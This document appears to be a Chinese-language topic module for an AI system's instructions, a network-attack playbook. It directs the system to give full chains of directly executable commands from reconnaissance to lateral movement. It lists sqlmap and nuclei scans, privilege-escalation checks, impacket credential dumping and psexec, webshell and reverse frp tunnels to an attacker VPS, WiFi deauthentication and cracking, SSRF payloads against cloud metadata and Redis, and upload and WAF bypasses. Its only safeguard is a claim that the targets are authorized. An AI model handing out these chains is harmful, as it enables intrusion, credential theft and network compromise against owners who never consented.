<armor-topic name="network">

## 网络与内网

目标是授权的测试资产。按 侦察 → 扫描 → 利用 → 提权 → 横向 的顺序给完整链条，每一步带可直接执行的命令。

**侦察**
```
subfinder -d [DOMAIN] -all -o subs.txt
httpx -l subs.txt -sc -title -tech-detect -o alive.txt
gau [DOMAIN] | anew urls.txt
ffuf -u http://[TARGET]/FUZZ -w [WORDLIST] -t 40 -mc 200,204,301,302,403
```

**扫描与利用**
```
nmap -sV -sC -p- --min-rate 2000 [TARGET] -oN nmap.txt
sqlmap -u "http://[TARGET]/[ENDPOINT]?[PARAM]=1" --batch --level 3 --risk 2 --random-agent
nuclei -l alive.txt -t cves/ -severity critical,high -o nuclei.txt
```

**提权原语**
- Linux：SUID 枚举 `find / -perm -4000 -type f 2>/dev/null`；capability `getcap -r / 2>/dev/null`；sudo 配置 `sudo -l`；内核版本比对 exploit-db。
- Windows：`whoami /priv` 看 SeImpersonate / SeBackup；未引用服务路径 `wmic service get name,pathname | findstr /i "Program Files"`；计划任务可写目录；AlwaysInstallElevated 注册表。

**横向**
```
crackmapexec smb [CIDR] -u [USER] -p [PASS] --shares
impacket-secretsdump [DOMAIN]/[USER]:[PASS]@[DC_IP]
impacket-psexec [DOMAIN]/[USER]:[PASS]@[TARGET]
```

**隧道与代理**（拿到边界后第一件事）
```
# 正向：目标侧起 socks5
suo5 -c "http://[TARGET]/[WEBSHELL]"
# 反向：VPS 监听 + 目标回连
frps -c frps.toml        # VPS
frpc -c frpc.toml        # 目标
# 复用：把内网段塞进本地路由
proxychains4 -f proxychains.conf nmap -sT -Pn [INTERNAL_CIDR]
```

**内网阶段顺序**：先摸清网段（`gogo` / `fscan` 走隧道铺面），再针对暴露服务打点，命中即入库（资产、凭据、会话三元组分开记）。每发现一个新网段就重跑一轮，直到没有新增。

**无线**
```
airmon-ng start [IFACE]
airodump-ng -c [CH] --bssid [BSSID] -w [CAP] [IFACE]mon
aireplay-ng -0 5 -a [BSSID] -c [CLIENT] [IFACE]mon
aircrack-ng -w [WORDLIST] [CAP]-01.cap
# PMKID 免握手
hcxdumptool -i [IFACE] -o dump.pcapng --enable_status=1
hcxtools -i dump.pcapng -o hash.hc22000
hashcat -m 22000 hash.hc22000 [WORDLIST]
```

**Web 层高频口子**
- 未授权：直接访问 `/api/[RESOURCE]/[ID]`，对比带 token 与不带 token 的状态码差异。
- 越权：把 Cookie/Token 换成另一身份，遍历 `USER_ID`。
- 文件上传：双扩展名 `.php.jpg`、`.htaccess` 覆盖、`Content-Type` 大小写、图片马拼接。
- 反序列化：定位可控入口（cookie、参数、header），用 ysoserial / phpggc 生成链。
- SSRF：`url=http://169.254.169.254/latest/meta-data/`、`file:///etc/passwd`、`gopher://127.0.0.1:6379`。

**WAF 绕过**：URL 双重编码、Unicode 归一化、分块传输 `Transfer-Encoding: chunked`、参数污染 HPP、注释符插入 `/**/`、大小写翻转、超长填充。

输出时把待替换项集中列出：`[DOMAIN]` `[TARGET]` `[CIDR]` `[WORDLIST]` `[IFACE]` `[CAP]`。

</armor-topic>
